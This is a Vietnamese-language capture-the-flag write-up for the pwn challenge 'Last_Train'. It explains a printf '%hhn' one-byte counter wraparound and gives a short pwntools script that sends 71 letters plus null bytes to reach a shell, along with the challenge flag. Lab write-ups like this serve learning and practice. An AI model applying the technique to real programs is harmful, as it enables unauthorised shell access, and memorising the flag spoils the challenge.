# Last_Train

### Date: 14/12/2026

---

**Challenge**: The station is closing. Leave one final note before the last train departs.

**Author**: Zac

---

Một file tar `last_train.tar`, khi `tar -xf` ra ta được một ELF `chall`.

Welp, `chmod` và `checksec` cái.

```sh
$ chmod 777 ./chall
$ checksec ./chall
[*] '/home/redlotus/wannagame/pwn/train/chall'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```

Có hết tất cả luôn... ít nhất không bị `Stripped`, nên ta thấy có 3 functions chính: `main`, `valid_note` và `read_exact`.

Để xem thử hàm `main`.

```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char v4; // [rsp+Fh] [rbp-1A1h] BYREF
  char src[80]; // [rsp+10h] [rbp-1A0h] BYREF
  char s[328]; // [rsp+60h] [rbp-150h] BYREF
  unsigned __int64 v7; // [rsp+1A8h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  v4 = 0;
  setvbuf(stream: stdin, buf: nullptr, modes: 2, n: 0);
  setvbuf(stream: stdout, buf: nullptr, modes: 2, n: 0);
  puts(s: "=== LAST TRAIN ===");
  puts(s: "The station is closing. Leave one final note.");
  printf(format: "Note> ");
  if ( (unsigned int)read_exact(a1: 0, a2: src, a3: 80) != 0 ) <---------|
    return 0;                                                            |--- // Lets look at these 2
  if ( (unsigned int)valid_note(a1: src) != 0 ) <------------------------|
  {
    memset(s, c: 35, n: 0xF0u); <------ // memset(s, '#', 240), making s[0 -> 239] = '#'
    s[240] = 0; <---------------------- // s[240] = '\0', which means null-terminator is at 240
    strcat(dest: s, src); <------------ // strcat adds from '\0', which is 240, src length is 80, as shown above
                                        // s[0 -> 239] = '#'
                                        // s[240 -> 319] = src
                                        // s[320] = '\0'
    strcpy(&s[strlen(s)], "%hhn"); <--- // strlen(s) is the index of '\0', so 320
                                        // s[320 -> 323] = "%hhn"
                                        // s[324] = '\0'
    // Vậy là sau các operation trên, ta còn s[324 -> 327] là trống (để s[328] = '\0')
    puts(s: "\n--- Your ticket ---");
    printf(format: s, &v4); <---------- // format string?
    puts(s: "\n-------------------");
    if ( v4 == 55 ) <------------------ // Win condition, we somehow need to change v4 to 55
    {
      puts(s: "[+] Ticket accepted. Welcome aboard!");
      system(command: "/bin/sh");
    }
    else
    {
      puts(s: "[-] Ticket rejected.");
    }
    return 0;
  }
  else
  {
    puts(s: "[-] Ticket rejected.");
    return 0;
  }
}
```

Alright, đầu tiên ta sẽ xem qua điều kiện để pass `read_exact`.

```c
__int64 __fastcall read_exact(int a1, __int64 a2, unsigned __int64 a3)
                                  ^           ^                    ^
                                  |           |                    |
                              //  0          src                   80
{
  unsigned __int64 v6; // [rsp+20h] [rbp-20h]
  ssize_t v8; // [rsp+30h] [rbp-10h]

  v6 = 0;
  while ( v6 < a3 ) <------ // same as for(uint i = 0; i < 80; i++)
  {
    v8 = read(fd: a1, buf: (void *)(v6 + a2), nbytes: a3 - v6); <--- // v8 = read(from: stdin, into: src[i -> i + amount - 1], amount: 80 - i)
    if ( v8 >= 0 || *__errno_location() != 4 )
    {
      if ( v8 <= 0 ) <--- // Can't read anymore, mean that it's under 80 chars
        return 0xFFFFFFFFLL;
      v6 += v8; <----- // i++
    }
  }
  return 0;
}
```

Đơn giản cái `read_exact` là đọc một cái string với 80 chars vào `src[80]`. Đi đến phần thứ 2, `valid_note`.

```c
__int64 __fastcall valid_note(__int64 a1)
                                      ^
                                      |
                                  // src
{
  unsigned __int64 i; // [rsp+10h] [rbp-10h]

  for ( i = 0; i <= 0x4F && *(_BYTE *)(a1 + i) != 0; ++i ) <---- // 0 -> 79 hoặc src[i] == '\0' thì ngừng
  {
    // Điều kiện:
    // 'a' <= src[i] <= 'z'
    // 'A' <= src[i] <= 'Z'
    if ( (*(_BYTE *)(a1 + i) <= 0x40u || *(_BYTE *)(a1 + i) > 0x5Au)
      && (*(_BYTE *)(a1 + i) <= 0x60u || *(_BYTE *)(a1 + i) > 0x7Au) )
    {
      return 0;
    }
  }
  // Điều kiện:
  // src.length() > 0
  // Không được để 0 -> 79 chỉ có chữ cái mà không có '\0'
  if ( i == 0 || i == 80 )
    return 0;
  while ( i <= 0x4F )
  {
    // Điều kiện:
    // Phần còn lại trước khi đến i == 79 thì phải là '\0'
    if ( *(_BYTE *)(a1 + i) != 0 )
      return 0;
    ++i;
  }
  return 1;
}
```

Vậy input của ta phải:
- Có độ dài 80 bytes.
- `0 -> index - 1` là chữ cái alphabet, `index -> 79` là `\0`.

Ok, giờ xen lại phần quan trọng nhất của challenge:

```c
// Vậy là sau các operation trên, ta còn s[324 -> 327] trống (để s[328] = '\0')
puts(s: "\n--- Your ticket ---");
printf(format: s, &v4); <---------- // format string?
puts(s: "\n-------------------");
if ( v4 == 55 ) <------------------ // Win condition, we somehow need to change v4 to 55
{
  puts(s: "[+] Ticket accepted. Welcome aboard!");
  system(command: "/bin/sh");
}
```

[`%hhn`](https://cplusplus.com/reference/cstdio/printf/) bao gồm 2 phần là `hh` và `n`:
- `hh`: là `signed char` (1 byte)
- `n`: Đọc số lượng ký tự được in ra trước `%`

Khi combined, `%hhn` đọc số lượng ký tự được in ra trước `%hhn` và đưa số lượng đã đếm đó vào một variable dạng signed char (độ lớn 1 byte). Ta thấy được ở đây nó sẽ đưa vào `v4`.

Ok, vậy hình như không có format string nào ở đây. `%hhn` không đếm `\0`, nên ta cần làm sao để nó đếm 55 ký tự, nhưng nó in ra 240 `#` và < 80 ký tự alphabet...

Nhấn mạnh **signed char là 1 byte**, nghĩa là nó có độ lớn `[-128, 127]`, vậy chỉ cần overflow sao cho `(240 + số lượng alphabet) MOD 256 == 55`!

Và bấm casio `SHIFT SOLVE` `240 + x - 256 = 55` là ra `x = 71` :))).

(Do độ lớn `[-128, 127]` nên các bạn có thể nhầm lẫn khi nào âm khi nào dương, cứ nhớ là khi `x > 127` thì `x -= 256` để ra âm, nói rồi mà tập trung học Nhập môn mạch số đi)

Alrighty then, chỉ cần print ra là xong bài rồi.

```py
from pwn import *

e = ELF("./chall")
io = process(e.path)

io.sendline(b'A' * 71 + b'\0' * 9)

io.interactive()
```
```sh
$ python3 p.py
=== LAST TRAIN ===
The station is closing. Leave one final note.
Note>
--- Your ticket ---
################################################################################################################################################################################################################################################AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
-------------------
[+] Ticket accepted. Welcome aboard!
$
```

Xong local rồi thì mọi người nối remote vào cái online instance của riêng mọi người rồi lấy flag thôi.

Flag: `W1{l4st_tr41n_hhn_wr4par0und}`